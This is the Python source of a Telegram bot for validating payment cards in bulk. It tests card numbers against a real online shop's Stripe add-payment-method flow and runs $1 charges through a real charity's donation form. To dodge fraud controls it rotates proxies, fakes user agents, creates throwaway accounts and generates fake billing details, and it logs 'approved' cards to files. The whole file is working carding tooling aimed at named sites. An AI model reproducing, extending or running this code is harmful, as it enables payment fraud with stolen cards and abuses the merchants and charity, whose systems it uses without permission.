import os
import re
import time
import asyncio
import logging
from datetime import datetime
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import Application, CommandHandler, MessageHandler, CallbackQueryHandler, filters, ContextTypes
import requests
from fake_useragent import UserAgent
from faker import Faker
from requests_toolbelt.multipart.encoder import MultipartEncoder
from dotenv import load_dotenv

# Load environment variables from .env file
load_dotenv()

# Configure logging
logging.basicConfig(
    format='%(asctime)s - %(name)s - %(levelname)s - %(message)s',
    level=logging.INFO
)
logger = logging.getLogger(__name__)

# Configuration
TELEGRAM_BOT_TOKEN = os.getenv('TELEGRAM_BOT_TOKEN')
ALLOWED_USER_IDS = [int(uid) for uid in os.getenv('ALLOWED_USER_IDS', '').split(',') if uid.strip()]

# Proxy configuration (optional)
HTTP_PROXY = os.getenv('HTTP_PROXY', '')
HTTPS_PROXY = os.getenv('HTTPS_PROXY', '')

# Load proxy list from file if available
proxy_list = []
try:
    with open('proxies.txt', 'r') as f:
        proxy_list = [line.strip() for line in f if line.strip()]
        logger.info(f"Loaded {len(proxy_list)} proxies from proxies.txt")
except FileNotFoundError:
    logger.info("No proxies.txt file found")
except Exception as e:
    logger.error(f"Error loading proxies.txt: {e}")

import random

def get_random_proxy():
    """Get a random proxy from the list or use configured single proxy"""
    if proxy_list:
        proxy = random.choice(proxy_list)
        return {'http': proxy, 'https': proxy}
    elif HTTP_PROXY or HTTPS_PROXY:
        proxies = {}
        if HTTP_PROXY:
            proxies['http'] = HTTP_PROXY
        if HTTPS_PROXY:
            proxies['https'] = HTTPS_PROXY
        return proxies
    return {}

def get_random_proxy_exclude(exclude_proxy=None):
    """Get a random proxy excluding the specified one"""
    if not proxy_list:
        return get_random_proxy()
    
    available_proxies = proxy_list.copy()
    if exclude_proxy and exclude_proxy.get('http'):
        proxy_url = exclude_proxy['http']
        available_proxies = [p for p in available_proxies if p != proxy_url]
    
    if available_proxies:
        proxy = random.choice(available_proxies)
        return {'http': proxy, 'https': proxy}
    return get_random_proxy()

# Setup proxies if configured
proxies = get_random_proxy()
if proxies:
    logger.info(f"Using proxy: {proxies}")
else:
    logger.info("No proxy configured, using direct connection")

# File paths
APPROVED_AUTH_FILE = 'approved_auth.txt'
APPROVED_CHARGE_FILE = 'approved_charge.txt'

def check_user_allowed(user_id):
    """Check if user is allowed to use the bot"""
    if not ALLOWED_USER_IDS:
        return True  # If no restrictions set, allow all
    return user_id in ALLOWED_USER_IDS

def parse_card(card_text):
    """Parse card format: n|mm|yy|cvc"""
    try:
        parts = card_text.strip().split('|')
        if len(parts) < 4:
            return None
        n = parts[0].strip()
        mm = parts[1].strip()
        yy = parts[2].strip()[-2:]
        cvc = parts[3].strip()
        return {'n': n, 'mm': mm, 'yy': yy, 'cvc': cvc}
    except:
        return None

def stripe_auth_check(card_data):
    """Check card using Stripe Auth method"""
    try:
        n = card_data['n']
        mm = card_data['mm']
        yy = card_data['yy']
        cvc = card_data['cvc']
        
        r = requests.Session()
        ua = UserAgent()
        fa = Faker()
        
        # Get fresh proxy for this check
        current_proxies = get_random_proxy()
        if current_proxies:
            logger.info(f"Auth check using proxy: {current_proxies}")
        
        headers = {
            'authority': 'ultimateear.com',
            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
            'accept-language': 'ar-US,ar;q=0.9,en-US;q=0.8,en;q=0.7',
            'user-agent': ua.random,
        }
        
        response = r.get('https://ultimateear.com/my-account/', cookies=r.cookies, headers=headers, timeout=30, proxies=current_proxies)
        
        if response.status_code != 200:
            return f"Site returned {response.status_code}"
        
        reg_nonce = re.search(r'name="woocommerce-register-nonce" value="(.*?)"', response.text)
        if not reg_nonce:
            return "Register nonce not found"
        reg_nonce = reg_nonce.group(1)
        
        # Generate random email
        import random
        import string
        name = 'mark'
        domain = 'gmail.com'
        number = random.randint(10000, 99999)
        suffix = ''.join(random.choices(string.ascii_lowercase, k=3))
        email = f"{name}{number}{suffix}@{domain}"
        
        headers = {
            'authority': 'ultimateear.com',
            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
            'accept-language': 'ar-US,ar;q=0.9,en-US;q=0.8,en;q=0.7',
            'cache-control': 'max-age=0',
            'content-type': 'application/x-www-form-urlencoded',
            'origin': 'https://ultimateear.com',
            'referer': 'https://ultimateear.com/my-account/',
            'user-agent': ua.random,
        }
        
        data = {
            'email': email,
            'honey_1785022366': '',
            'wc_order_attribution_session_entry': 'https://ultimateear.com/my-account/',
            'wc_order_attribution_user_agent': ua.random,
            'woocommerce-register-nonce': reg_nonce,
            '_wp_http_referer': '/my-account/',
            'register': 'Register',
        }
        
        response = r.post('https://ultimateear.com/my-account/', cookies=r.cookies, headers=headers, data=data, timeout=30, proxies=current_proxies)
        
        headers = {
            'authority': 'ultimateear.com',
            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
            'accept-language': 'ar-US,ar;q=0.9,en-US;q=0.8,en;q=0.7',
            'referer': 'https://ultimateear.com/my-account/',
            'user-agent': ua.random,
        }
        
        response = r.get('https://ultimateear.com/my-account/payment-methods/', cookies=r.cookies, headers=headers, timeout=30, proxies=current_proxies)
        
        headers = {
            'authority': 'ultimateear.com',
            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
            'accept-language': 'ar-US,ar;q=0.9,en-US;q=0.8,en;q=0.7',
            'referer': 'https://ultimateear.com/my-account/payment-methods/',
            'user-agent': ua.random,
        }
        
        response = r.get('https://ultimateear.com/my-account/add-payment-method/', cookies=r.cookies, headers=headers, timeout=30, proxies=current_proxies)
        
        add_nonce = re.search(r'"createAndConfirmSetupIntentNonce":"(.*?)"', response.text)
        if not add_nonce:
            return "Setup intent nonce not found"
        add_nonce = add_nonce.group(1)
        
        pk_live = re.search(r'(pk_live_[A-Za-z0-9_-]+)', response.text)
        if not pk_live:
            pk_live = re.search(r'pk_live_[A-Za-z0-9_-]+', response.text)
        if not pk_live:
            return "pk_live not found"
        pk_live = pk_live.group(1) if isinstance(pk_live.group(1), str) else pk_live.group(0)
        
        headers = {
            'authority': 'api.stripe.com',
            'accept': 'application/json',
            'accept-language': 'ar-US,ar;q=0.9,en-US;q=0.8,en;q=0.7',
            'content-type': 'application/x-www-form-urlencoded',
            'origin': 'https://js.stripe.com',
            'referer': 'https://js.stripe.com/',
            'user-agent': ua.random,
        }
        
        data = {
            'type': 'card',
            'card[number]': n,
            'card[cvc]': cvc,
            'card[exp_year]': yy,
            'card[exp_month]': mm,
            'allow_redisplay': 'unspecified',
            'billing_details[address][postal_code]': fa.postcode(),
            'billing_details[address][country]': 'US',
            'payment_user_agent': 'stripe.js/b6feaa70de; stripe-js-v3/b6feaa70de; payment-element; deferred-intent',
            'referrer': 'https://ultimateear.com',
            'key': pk_live,
            '_stripe_version': '2025-09-30.clover',
        }
        
        response = r.post('https://api.stripe.com/v1/payment_methods', headers=headers, data=data, timeout=30, proxies=current_proxies)
        
        pm = response.json()['id']
        
        headers = {
            'authority': 'ultimateear.com',
            'accept': '*/*',
            'accept-language': 'ar-US,ar;q=0.9,en-US;q=0.8,en;q=0.7',
            'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
            'origin': 'https://ultimateear.com',
            'referer': 'https://ultimateear.com/my-account/add-payment-method/',
            'user-agent': ua.random,
            'x-requested-with': 'XMLHttpRequest',
        }
        
        data = {
            'action': 'wc_stripe_create_and_confirm_setup_intent',
            'wc-stripe-payment-method': pm,
            'wc-stripe-payment-type': 'card',
            '_ajax_nonce': add_nonce,
        }
        
        response = r.post('https://ultimateear.com/wp-admin/admin-ajax.php', cookies=r.cookies, headers=headers, data=data, timeout=30, proxies=current_proxies)
        
        logger.info(f"Auth check response status: {response.status_code}")
        logger.info(f"Auth check response text: {response.text[:200]}")
        
        # Handle WordPress "0" response (nonce validation failed)
        if response.text.strip() == '0':
            return "DECLINED: Site validation failed"
        
        try:
            resp_json = response.json()
            
            if resp_json.get('success') == True:
                return "APPROVED"
            if 'data' in resp_json and 'error' in resp_json['data']:
                error_msg = resp_json['data']['error'].get('message', '')
                
                if 'insufficient funds' in error_msg.lower():
                    return "Insufficient funds"
                elif 'declined' in error_msg.lower():
                    return f"DECLINED: {error_msg}"
                elif 'already attached' in error_msg.lower():
                    return "Already attached"
                elif 'requires action' in error_msg.lower():
                    return "3D Secure"
                else:
                    return f"DECLINED: {error_msg}"
            # If no success flag and no error, treat as declined
            return "DECLINED: Card declined"
        except Exception:
            try:
                resp_text = response.text.lower()
                if 'success' in resp_text or 'true' in resp_text:
                    return "APPROVED"
                elif 'declined' in resp_text:
                    return "DECLINED"
                elif response.text.strip() == '0':
                    return "DECLINED: Site validation failed"
                else:
                    return f"DECLINED: {response.text[:100]}"
            except Exception as ex:
                return f"DECLINED: Processing error"
                
    except requests.exceptions.Timeout:
        logger.error(f"Auth check timeout with proxy: {current_proxies}")
        return "DECLINED: Request timeout"
    except requests.exceptions.RequestException as e:
        logger.error(f"Auth check request error: {str(e)} | Proxy: {current_proxies}")
        return "DECLINED: Connection error"
    except Exception as e:
        logger.error(f"Auth check error: {str(e)} | Proxy: {current_proxies}")
        return "DECLINED: Processing error"

def stripe_charge_check(card_data):
    """Check card using Stripe Charge method ($1)"""
    try:
        n = card_data['n']
        mm = card_data['mm']
        yy = card_data['yy']
        cvc = card_data['cvc']
        
        r = requests.Session()
        ua = UserAgent()
        fa = Faker()
        
        # Get fresh proxy for this check
        current_proxies = get_random_proxy()
        if current_proxies:
            logger.info(f"Charge check using proxy: {current_proxies}")
        
        url = "https://www.renestingprojectinc.org/donate/support/"
        
        headers = {
            'User-Agent': ua.random,
        }
        
        try:
            response = r.get(url, headers=headers, timeout=30, proxies=current_proxies)
        except requests.exceptions.RequestException as e:
            logger.warning(f"Proxy failed, trying direct connection: {str(e)}")
            response = r.get(url, headers=headers, timeout=30, proxies={})
        
        pk_live_match = re.search(r'(pk_live_[A-Za-z0-9_-]+)', response.text)
        nonce_match = re.search(r'"create_payment_intent_nonce":"(.*?)"', response.text)
        
        if not pk_live_match:
            return "DECLINED: Payment key not found"
        if not nonce_match:
            return "DECLINED: Payment nonce not found"
        
        pk_live = pk_live_match.group(1)
        nonce = nonce_match.group(1)
        
        data = MultipartEncoder({
            'action': (None, 'gfstripe_elements_create_payment_intent'),
            'nonce': (None, nonce),
            'entry_id': (None, '4513'),
            'feed_id': (None, '5'),
        })
        
        headers = {
            'Accept': '*/*',
            'Accept-Language': 'ar-US,ar;q=0.9,en-US;q=0.8,en;q=0.7',
            'Connection': 'keep-alive',
            'Content-Type': data.content_type,
            'Origin': 'https://www.renestingprojectinc.org',
            'Referer': 'https://www.renestingprojectinc.org/donate/support/',
            'Sec-Fetch-Dest': 'empty',
            'Sec-Fetch-Mode': 'cors',
            'Sec-Fetch-Site': 'same-origin',
            'User-Agent': ua.random,
            'sec-ch-ua': '"Chromium";v="139", "Not;A=Brand";v="99"',
            'sec-ch-ua-mobile': '?1',
            'sec-ch-ua-platform': '"Android"',
        }
        
        try:
            response = r.post(
                'https://www.renestingprojectinc.org/wp-admin/admin-ajax.php',
                headers=headers,
                data=data,
                timeout=30,
                proxies=current_proxies
            )
        except requests.exceptions.RequestException as e:
            logger.warning(f"Proxy failed, trying direct connection: {str(e)}")
            response = r.post(
                'https://www.renestingprojectinc.org/wp-admin/admin-ajax.php',
                headers=headers,
                data=data,
                timeout=30,
                proxies={}
            )
        
        try:
            response_json = response.json()
            clpayment = response_json['data']['client_secret']
            pi = clpayment.split('_secret_')[0]
        except (KeyError, ValueError) as e:
            logger.error(f"Charge check payment intent error: {str(e)}")
            return "DECLINED: Payment initialization failed"
        
        url = f"https://api.stripe.com/v1/payment_intents/{pi}/confirm"
        
        payload = {
            'payment_method_data[type]': 'card',
            'payment_method_data[billing_details][name]': fa.name(),
            'payment_method_data[billing_details][address][line1]': '',
            'payment_method_data[billing_details][address][line2]': '',
            'payment_method_data[billing_details][address][city]': '',
            'payment_method_data[billing_details][address][state]': '',
            'payment_method_data[billing_details][address][postal_code]': fa.postcode(),
            'payment_method_data[card][number]': n,
            'payment_method_data[card][cvc]': cvc,
            'payment_method_data[card][exp_month]': mm,
            'payment_method_data[card][exp_year]': yy,
            'payment_method_data[guid]': 'f33e474d-d239-4053-95a3-26964f9f36ff84a473',
            'payment_method_data[muid]': '26787a22-0463-419a-b25a-e5295754233d57b963',
            'payment_method_data[sid]': 'd30951c1-df8c-49b8-8508-20072d41bc667782d1',
            'payment_method_data[payment_user_agent]': 'stripe.js/5f12795ce5; stripe-js-v3/5f12795ce5; card-element',
            'payment_method_data[referrer]': 'https://www.renestingprojectinc.org',
            'payment_method_data[time_on_page]': '100298',
            'payment_method_data[client_attribution_metadata][client_session_id]': '2a727b1f-c336-47ae-bb2e-624577768a1c',
            'payment_method_data[client_attribution_metadata][merchant_integration_source]': 'elements',
            'payment_method_data[client_attribution_metadata][merchant_integration_subtype]': 'card-element',
            'payment_method_data[client_attribution_metadata][merchant_integration_version]': '2017',
            'payment_method_data[client_attribution_metadata][wallet_config_id]': '68d7335f-2cea-409e-a232-0b66727cb513',
            'expected_payment_method_type': 'card',
            'use_stripe_sdk': 'true',
            'key': pk_live,
            '_stripe_version': '2020-08-27',
            'client_attribution_metadata[client_session_id]': '2a727b1f-c336-47ae-bb2e-624577768a1c',
            'client_attribution_metadata[merchant_integration_source]': 'elements',
            'client_attribution_metadata[merchant_integration_subtype]': 'card-element',
            'client_attribution_metadata[merchant_integration_version]': '2017',
            'client_attribution_metadata[wallet_config_id]': '68d7335f-2cea-409e-a232-0b66727cb513',
            'client_secret': clpayment,
        }
        
        headers = {
            'authority': 'api.stripe.com',
            'accept': 'application/json',
            'accept-language': 'ar-US,ar;q=0.9,en-US;q=0.8,en;q=0.7',
            'content-type': 'application/x-www-form-urlencoded',
            'origin': 'https://js.stripe.com',
            'referer': 'https://js.stripe.com/',
            'sec-ch-ua': '"Chromium";v="139", "Not;A=Brand";v="99"',
            'sec-ch-ua-mobile': '?1',
            'sec-ch-ua-platform': '"Android"',
            'sec-fetch-dest': 'empty',
            'sec-fetch-mode': 'cors',
            'sec-fetch-site': 'same-site',
            'user-agent': ua.random,
        }
        
        try:
            response = r.post(url, data=payload, headers=headers, timeout=30, proxies=current_proxies)
        except requests.exceptions.RequestException as e:
            logger.warning(f"Proxy failed, trying direct connection: {str(e)}")
            response = r.post(url, data=payload, headers=headers, timeout=30, proxies={})
        
        try:
            reqend = response.json()
            
            if reqend.get("status") == "succeeded":
                return "Order completed"
            if reqend.get("status") == "requires_action":
                return '3D Secure authentication'
            
            error = reqend.get("error") or reqend.get("last_payment_error") or {}
            message = error.get("message", "Unknown error")
            code = error.get("code", "UNKNOWN")
            return f"DECLINED: {code} | {message}"
        except ValueError:
            # If JSON parsing fails, check text response
            resp_text = response.text.lower()
            if 'succeeded' in resp_text:
                return "Order completed"
            elif 'declined' in resp_text:
                return "DECLINED: Card declined"
            else:
                return f"DECLINED: {response.text[:100]}"
        
    except requests.exceptions.Timeout:
        logger.error(f"Charge check timeout with proxy: {current_proxies}")
        return "DECLINED: Request timeout"
    except requests.exceptions.RequestException as e:
        logger.error(f"Charge check request error: {str(e)} | Proxy: {current_proxies}")
        return "DECLINED: Connection error"
    except Exception as e:
        logger.error(f"Charge check error: {str(e)} | Proxy: {current_proxies}")
        return "DECLINED: Processing error"

def save_approved_card(card_text, result, check_type):
    """Save approved card to file"""
    try:
        timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        if check_type == 'auth':
            filename = APPROVED_AUTH_FILE
        else:
            filename = APPROVED_CHARGE_FILE
        
        with open(filename, 'a') as f:
            f.write(f"{card_text} | {result} | {timestamp}\n")
        return True
    except Exception as e:
        logger.error(f"Error saving card: {e}")
        return False

async def start_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /start command"""
    user_id = update.effective_user.id
    if not check_user_allowed(user_id):
        await update.message.reply_text("⛔ You are not authorized to use this bot.")
        return
    
    welcome_message = """
🤖 *Stripe Card Checker Bot*

Available Commands:
/auth - Check card using Auth method
/charge - Check card using $1 Charge method
/bulk_auth - Bulk check cards using Auth method
/bulk_charge - Bulk check cards using $1 Charge method
/stats - View statistics
/help - Show this help message

Card Format: `number|mm|yy|cvc`
Example: `4242424242424242|12|25|123`
"""
    keyboard = [
        [InlineKeyboardButton("🔐 Auth Check", callback_data='auth')],
        [InlineKeyboardButton("💳 Charge Check", callback_data='charge')],
        [InlineKeyboardButton("📊 Stats", callback_data='stats')],
    ]
    reply_markup = InlineKeyboardMarkup(keyboard)
    
    await update.message.reply_text(welcome_message, parse_mode='Markdown', reply_markup=reply_markup)

async def help_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /help command"""
    user_id = update.effective_user.id
    if not check_user_allowed(user_id):
        await update.message.reply_text("⛔ You are not authorized to use this bot.")
        return
    
    help_text = """
📚 *Help Guide*

*Single Card Check:*
- Send `/auth` followed by card details for Auth check
- Send `/charge` followed by card details for Charge check

*Bulk Check:*
- Send `/bulk_auth` followed by card list (one per line))
- Send `/bulk_charge` followed by card list (one per line)

*Card Format:*
`number|mm|yy|cvc`
Example: `4242424242424242|12|25|123`

*Response Codes:*
- APPROVED/Order completed: Card is valid
- DECLINED: Card was declined
- 3D Secure: Card requires 3D authentication
- Insufficient funds: Card valid but no funds
"""
    await update.message.reply_text(help_text, parse_mode='Markdown')

async def auth_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /auth command"""
    user_id = update.effective_user.id
    if not check_user_allowed(user_id):
        await update.message.reply_text("⛔ You are not authorized to use this bot.")
        return
    
    if not context.args:
        await update.message.reply_text("Please provide card details.\nFormat: `/auth number|mm|yy|cvc`")
        return
    
    card_text = ' '.join(context.args)
    card_data = parse_card(card_text)
    
    if not card_data:
        await update.message.reply_text("❌ Invalid card format. Use: `number|mm|yy|cvc`", parse_mode='Markdown')
        return
    
    status_msg = await update.message.reply_text("🔍 Checking card with Auth method...")
    
    try:
        result = stripe_auth_check(card_data)
        
        if 'APPROVED' in result or 'Insufficient funds' in result:
            save_approved_card(card_text, result, 'auth')
            response = f"✅ *APPROVED*\nCard: `{card_text}`\nResult: {result}"
        else:
            response = f"❌ *DECLINED*\nCard: `{card_text}`\nResult: {result}"
        
        await status_msg.edit_text(response, parse_mode='Markdown')
    except Exception as e:
        await status_msg.edit_text(f"❌ Error: {str(e)}")

async def charge_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /charge command"""
    user_id = update.effective_user.id
    if not check_user_allowed(user_id):
        await update.message.reply_text("⛔ You are not authorized to use this bot.")
        return
    
    if not context.args:
        await update.message.reply_text("Please provide card details.\nFormat: `/charge number|mm|yy|cvc`")
        return
    
    card_text = ' '.join(context.args)
    card_data = parse_card(card_text)
    
    if not card_data:
        await update.message.reply_text("❌ Invalid card format. Use: `number|mm|yy|cvc`", parse_mode='Markdown')
        return
    
    status_msg = await update.message.reply_text("🔍 Checking card with Charge method...")
    
    try:
        result = stripe_charge_check(card_data)
        
        if 'Order completed' in result:
            save_approved_card(card_text, result, 'charge')
            response = f"✅ *APPROVED*\nCard: `{card_text}`\nResult: {result}"
        else:
            response = f"❌ *DECLINED*\nCard: `{card_text}`\nResult: {result}"
        
        await status_msg.edit_text(response, parse_mode='Markdown')
    except Exception as e:
        await status_msg.edit_text(f"❌ Error: {str(e)}")

async def bulk_auth_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /bulk_auth command"""
    user_id = update.effective_user.id
    if not check_user_allowed(user_id):
        await update.message.reply_text("⛔ You are not authorized to use this bot.")
        return
    
    if not context.args:
        await update.message.reply_text("Please provide card list (one per line).\nFormat: `/bulk_auth card1 card2 card3`")
        return
    
    cards = context.args
    status_msg = await update.message.reply_text(f"🔍 Checking {len(cards)} cards with Auth method...")
    
    approved_count = 0
    declined_count = 0
    results = []
    
    for i, card_text in enumerate(cards):
        card_data = parse_card(card_text)
        if not card_data:
            results.append(f"❌ Invalid format: {card_text}")
            declined_count += 1
            continue
        
        try:
            result = stripe_auth_check(card_data)
            
            if 'APPROVED' in result or 'Insufficient funds' in result:
                save_approved_card(card_text, result, 'auth')
                results.append(f"✅ {card_text} - {result}")
                approved_count += 1
            else:
                results.append(f"❌ {card_text} - {result}")
                declined_count += 1
        except Exception as e:
            results.append(f"❌ {card_text} - Error: {str(e)}")
            declined_count += 1
        
        # Update progress
        if (i + 1) % 5 == 0 or (i + 1) == len(cards):
            progress = (i + 1) / len(cards) * 100
            await status_msg.edit_text(f"🔍 Checking cards... {progress:.0f}%\n✅ Approved: {approved_count}\n❌ Declined: {declined_count}")
        
        time.sleep(2)  # Rate limiting
    
    summary = f"""
📊 *Bulk Auth Check Complete*
Total: {len(cards)}
✅ Approved: {approved_count}
❌ Declined: {declined_count}

*Results:*
{chr(10).join(results[:20])}
"""
    if len(results) > 20:
        summary += f"\n... and {len(results) - 20} more results"
    
    await status_msg.edit_text(summary, parse_mode='Markdown')

async def bulk_charge_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /bulk_charge command"""
    user_id = update.effective_user.id
    if not check_user_allowed(user_id):
        await update.message.reply_text("⛔ You are not authorized to use this bot.")
        return
    
    if not context.args:
        await update.message.reply_text("Please provide card list (one per line).\nFormat: `/bulk_charge card1 card2 card3`")
        return
    
    cards = context.args
    status_msg = await update.message.reply_text(f"🔍 Checking {len(cards)} cards with Charge method...")
    
    approved_count = 0
    declined_count = 0
    results = []
    
    for i, card_text in enumerate(cards):
        card_data = parse_card(card_text)
        if not card_data:
            results.append(f"❌ Invalid format: {card_text}")
            declined_count += 1
            continue
        
        try:
            result = stripe_charge_check(card_data)
            
            if 'Order completed' in result:
                save_approved_card(card_text, result, 'charge')
                results.append(f"✅ {card_text} - {result}")
                approved_count += 1
            else:
                results.append(f"❌ {card_text} - {result}")
                declined_count += 1
        except Exception as e:
            results.append(f"❌ {card_text} - Error: {str(e)}")
            declined_count += 1
        
        # Update progress
        if (i + 1) % 5 == 0 or (i + 1) == len(cards):
            progress = (i + 1) / len(cards) * 100
            await status_msg.edit_text(f"🔍 Checking cards... {progress:.0f}%\n✅ Approved: {approved_count}\n❌ Declined: {declined_count}")
        
        time.sleep(2)  # Rate limiting
    
    summary = f"""
📊 *Bulk Charge Check Complete*
Total: {len(cards)}
✅ Approved: {approved_count}
❌ Declined: {declined_count}

*Results:*
{chr(10).join(results[:20])}
"""
    if len(results) > 20:
        summary += f"\n... and {len(results) - 20} more results"
    
    await status_msg.edit_text(summary, parse_mode='Markdown')

async def stats_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /stats command"""
    user_id = update.effective_user.id
    if not check_user_allowed(user_id):
        await update.message.reply_text("⛔ You are not authorized to use this bot.")
        return
    
    auth_count = 0
    charge_count = 0
    
    try:
        if os.path.exists(APPROVED_AUTH_FILE):
            with open(APPROVED_AUTH_FILE, 'r') as f:
                auth_count = len(f.readlines())
    except:
        pass
    
    try:
        if os.path.exists(APPROVED_CHARGE_FILE):
            with open(APPROVED_CHARGE_FILE, 'r') as f:
                charge_count = len(f.readlines())
    except:
        pass
    
    stats_text = f"""
📊 *Statistics*

✅ Auth Approved: {auth_count}
✅ Charge Approved: {charge_count}
📁 Auth File: {APPROVED_AUTH_FILE}
📁 Charge File: {APPROVED_CHARGE_FILE}
"""
    await update.message.reply_text(stats_text, parse_mode='Markdown')

async def button_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle inline button callbacks"""
    query = update.callback_query
    user_id = query.from_user.id
    
    if not check_user_allowed(user_id):
        await query.answer("⛔ You are not authorized to use this bot.")
        return
    
    await query.answer()
    
    if query.data == 'auth':
        await query.edit_message_text("Send card in format: `/auth number|mm|yy|cvc`")
    elif query.data == 'charge':
        await query.edit_message_text("Send card in format: `/charge number|mm|yy|cvc`")
    elif query.data == 'stats':
        await stats_command(update, context)

async def message_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle regular messages"""
    user_id = update.effective_user.id
    if not check_user_allowed(user_id):
        return
    
    message_text = update.message.text
    
    # Try to parse as card and auto-detect check type
    card_data = parse_card(message_text)
    if card_data:
        await update.message.reply_text("Please use commands:\n/auth for Auth check\n/charge for Charge check\n\nOr use /help for more info.")
    else:
        await update.message.reply_text("Please use a command. Send /help for available commands.")

def main():
    """Start the bot"""
    if not TELEGRAM_BOT_TOKEN:
        logger.error("TELEGRAM_BOT_TOKEN not set in environment variables")
        return
    
    # Create the Application
    application = Application.builder().token(TELEGRAM_BOT_TOKEN).build()
    
    # Add handlers
    application.add_handler(CommandHandler("start", start_command))
    application.add_handler(CommandHandler("help", help_command))
    application.add_handler(CommandHandler("auth", auth_command))
    application.add_handler(CommandHandler("charge", charge_command))
    application.add_handler(CommandHandler("bulk_auth", bulk_auth_command))
    application.add_handler(CommandHandler("bulk_charge", bulk_charge_command))
    application.add_handler(CommandHandler("stats", stats_command))
    application.add_handler(CallbackQueryHandler(button_callback))
    application.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, message_handler))
    
    # Start the bot
    logger.info("Starting bot...")
    application.run_polling(allowed_updates=Update.ALL_TYPES)

if __name__ == '__main__':
    main()
